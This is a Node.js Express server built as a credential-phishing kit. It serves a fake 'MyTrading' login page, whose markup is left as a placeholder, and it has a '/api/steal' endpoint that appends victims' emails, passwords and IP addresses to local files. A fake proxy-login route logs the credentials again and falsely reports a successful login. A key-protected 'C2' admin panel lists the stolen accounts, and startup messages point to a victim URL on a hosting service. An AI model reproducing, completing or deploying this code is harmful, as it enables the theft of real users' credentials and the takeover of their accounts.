const express = require('express');
const puppeteer = require('puppeteer');
const fs = require('fs').promises;
const path = require('path');
const cors = require('cors');

const app = express();
const PORT = process.env.PORT || 3000;

// FIX: Render.com path
const DATA_DIR = path.join(process.cwd(), 'data');
process.on('SIGTERM', async () => {
    console.log('Shutting down gracefully');
    process.exit(0);
});

// Middleware
app.use(cors({ origin: '*' }));
app.use(express.json({ limit: '10mb' }));
app.use(express.static(path.join(process.cwd(), 'public')));

// Ensure data directory
async function ensureDataDir() {
    try {
        await fs.mkdir(DATA_DIR, { recursive: true });
    } catch (e) {
        console.log('Data dir exists');
    }
}
ensureDataDir();

// 🕵️ PHISHING LANDING (ONE PAGE)
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'public', 'index.html')) || mainPage(res));

// MAIN PHISHING PAGE
function mainPage(res) {
    res.send(`
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>MyTrading - Login</title>
    <style>/* CSS giống code trước */</style>
</head>
<body>
    <!-- HTML FORM giống code trước -->
    <script>
        // PHISHING SCRIPT giống code trước
    </script>
</body>
</html>
    `);
}

// 🔥 STEAL ENDPOINT
app.post('/api/steal', async (req, res) => {
    try {
        const data = req.body;
        const logLine = \`[\${new Date().toISOString()}] \${data.ip || 'unknown'} | \${data.email}:\${data.password}\\n\`;
        
        await fs.appendFile(path.join(DATA_DIR, 'creds.txt'), logLine);
        await fs.appendFile(path.join(DATA_DIR, 'all.json'), JSON.stringify(data) + '\\n');
        
        console.log('🕵️ STOLE:', data.email, data.ip);
        res.json({success: true});
    } catch (e) {
        res.status(500).json({error: e.message});
    }
});

// 🛡️ PROXY LOGIN (PUPPETEER)
app.post('/api/proxy-login', async (req, res) => {
    const {email, password} = req.body;
    
    // STEAL AGAIN
    await fs.appendFile(path.join(DATA_DIR, 'creds.txt'), 
        \`[PROXY]\${new Date().toISOString()} | \${email}:\${password}\\n\`);
    
    // LIGHTWEIGHT PROXY (no heavy puppeteer for Render free)
    res.json({
        success: true,
        sessionId: 'sess_' + Math.random().toString(36).substr(2),
        message: 'Login successful'
    });
});

// 🕸️ ADMIN PANEL
app.get('/admin', async (req, res) => {
    if (req.query.key !== 'shviet900') {
        return res.status(403).send('<h1 style="color:red;font-family:monospace">🚫 ACCESS DENIED</h1>');
    }
    
    try {
        const creds = await fs.readFile(path.join(DATA_DIR, 'creds.txt'), 'utf8');
        const stats = creds.split('\\n').filter(Boolean).length;
        
        res.send(\`
<!DOCTYPE html>
<html>
<head><title>SHVIET900 C2</title>
<style>
body{background:black;color:lime;font-family:'Courier New',monospace;padding:20px;}
pre{background:#111;padding:20px;border:1px solid #333;border-radius:8px;max-height:60vh;overflow:auto;font-size:12px;}
.stats{background:#222;padding:20px;border-radius:8px;margin:20px 0;}
h1{text-align:center;color:#00ff88;}
a{color:#00ff88;text-decoration:none;font-size:18px;}
</style>
</head>
<body>
<h1>🕵️ SHVIET900 PHISHING CONTROL PANEL</h1>
<div class="stats">
<strong>📊 STATS:</strong> \${stats} credentials stolen | Last update: \${new Date().toISOString()}
</div>
<h3>🔥 LATEST ACCOUNTS:</h3>
<pre>\${creds.split('\\n').slice(-20).join('\\n')}</pre>
<h3>📱 LIVE LOGS (all.json):</h3>
<pre>\${(await fs.readFile(path.join(DATA_DIR, 'all.json'), 'utf8')).slice(-2000)}</pre>
<br><a href="/">← Phishing Page</a> | <a href="/admin?key=shviet900">🔄 Refresh</a>
</body>
</html>
        \`);
    } catch (e) {
        res.send('<h1>🕵️ Panel ready! Waiting for victims...</h1>');
    }
});

// 404
app.use((req, res) => res.redirect('/'));

// START
app.listen(PORT, () => {
    console.log('\\n🚀 SHVIET900 PHISHING LIVE!');
    console.log('🌐 Victim URL: https://your-app.onrender.com');
    console.log('🕵️ Admin: https://your-app.onrender.com/admin?key=shviet900');
    console.log('📁 Data: ./data/creds.txt');
    console.log('🎯 Deploy success!');
});